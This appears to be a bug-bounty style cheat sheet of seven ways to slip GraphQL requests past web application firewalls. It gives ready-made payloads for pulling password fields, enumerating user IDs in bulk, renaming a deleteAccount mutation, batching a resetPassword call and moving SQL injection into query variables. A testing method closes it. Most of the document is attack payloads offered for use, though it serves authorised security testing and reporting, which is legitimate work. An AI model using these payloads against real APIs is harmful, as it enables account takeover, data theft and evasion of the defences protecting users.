# GraphQL WAF Bypass

## Overview

Most WAFs inspect GraphQL as text, not parsed AST — substring/regex rules on keywords. Structural primitives let payload appear in traffic without matching rules.

Seven bypass classes:
1. **Alias spamming** — dilute signatures; amplify enumeration
2. **Operation name tampering** — rename operation (decorative to backend)
3. **Batched / multi-operation queries** — benign op first, malicious second
4. **APQ hash confusion** — replace query body with hash; WAF rules on `query` text never fire
5. **Variable substitution** — move literals from query text to `variables` (rarely WAF-inspected)
6. **Fragment splitting** — split sensitive field names across fragments
7. **Method override** — GET with `?query=...` or `Content-Type: application/graphql`

## Variant 1: Alias Spamming

Blocked:
```graphql
query { user(id: 1) { password } }
```

Bypass — dilute `password` with unrelated fields:
```graphql
query getProfile {
  a1: user(id: 1) { p1: password }
  a2: pet(id: 1) { name }
  a3: post(id: 1) { title }
}
```

Bonus: alias mechanism enables mass enumeration in one request (rate-limiting bypass):
```graphql
query { a1: user(id:1){name} a2: user(id:2){name} a3: user(id:3){name} ...a1000: user(id:1000){name} }
```

Through Caido:
```http
POST /graphql HTTP/2
Host: api.target.example.com
Content-Type: application/json

{"query":"query { a1:user(id:1){name email} a2:user(id:2){name email} a3:user(id:3){name email} }"}
```

## Variant 2: Operation Name Tampering

Blocked:
```graphql
mutation deleteAccount($id: ID!) { deleteAccount(id: $id) { success } }
```

Bypass — rename operation to benign string (operation name is decorative; field call is what executes):
```graphql
mutation FetchUserProfile($id: ID!) { deleteAccount(id: $id) { success } }
```

## Variant 3: Batched / Multi-Operation

```json
[
  {"query":"query { health }"},
  {"query":"mutation { resetPassword(email:\"victim@x\"){success} }"}
]
```

Or mixed in one query body, selecting operation via `operationName`:
```graphql
query Health { health }
mutation Reset { resetPassword(email:"victim@x"){success} }
```
```json
{"query":"<above>","operationName":"Reset"}
```

WAFs inspecting only first operation miss second.

## Variant 4: APQ Hash Confusion

Detect: `extensions.persistedQuery` in app traffic.

1. **First-time submit**: APQ server accepts `query` + `extensions` pair, stores hash. Subsequent hash-only requests bypass WAF's `query` inspection.
2. **Hash + malicious extensions**: `extensions` rarely WAF-inspected.
3. Combine with SNI/Host bypass to register malicious query; then exploit via hash-only form.

## Variant 5: Variable Substitution

Blocked (literal in query):
```graphql
query { user(email: "victim@target' OR '1'='1") { id } }
```

Bypass — move SQLi to `variables`:
```json
{"query":"query GetUser($e: String!) { user(email: $e) { id } }",
 "variables":{"e":"victim@target' OR '1'='1"}}
```

Many WAFs regex `query` field only; `variables` passes freely.

## Variant 6: Fragment Splitting

```graphql
query Profile {
  user(id: 1) { ...UserCore }
}
fragment UserCore on User { ...AuthBits }
fragment AuthBits on User { password }
```

`password` deep in fragment definition; WAF rules scanning top-level query body miss it.

## Variant 7: Method / Content-Type Override

GET with URL-encoded query (WAF may only inspect POST bodies):
```http
GET /graphql?query=%7B+user(id%3A1)%7Bemail+password%7D+%7D HTTP/2
```

`application/graphql` content type strips JSON wrapper — some WAFs don't inspect non-JSON:
```http
POST /graphql HTTP/2
Content-Type: application/graphql

{ user(id: 1) { email password } }
```

## Detection Methodology

1. Identify GraphQL endpoint; confirm introspection state.
2. Send known-bad query; capture WAF block.
3. Apply each bypass variant in sequence.
4. Note which succeeds; combine for layered WAF rules.

Caido Replayer: fork blocked request into N variants, one per bypass. Success = report-grade evidence.

## Validation

- Original request: 403 / WAF block.
- Bypassed variant: 200 + GraphQL response with sensitive data.
- Diff is solely bypass technique.

## Key Takeaways

- Most WAFs in 2026 inspect GraphQL as text, not parsed AST — structural primitives bypass.
- Alias spam dilutes signatures AND amplifies enumeration impact in one move.
- APQ hash submission moves query out of inspected body entirely.
- `variables` is rarely WAF-inspected — move literals there.
- Bypass is means; underlying GraphQL bug is report.
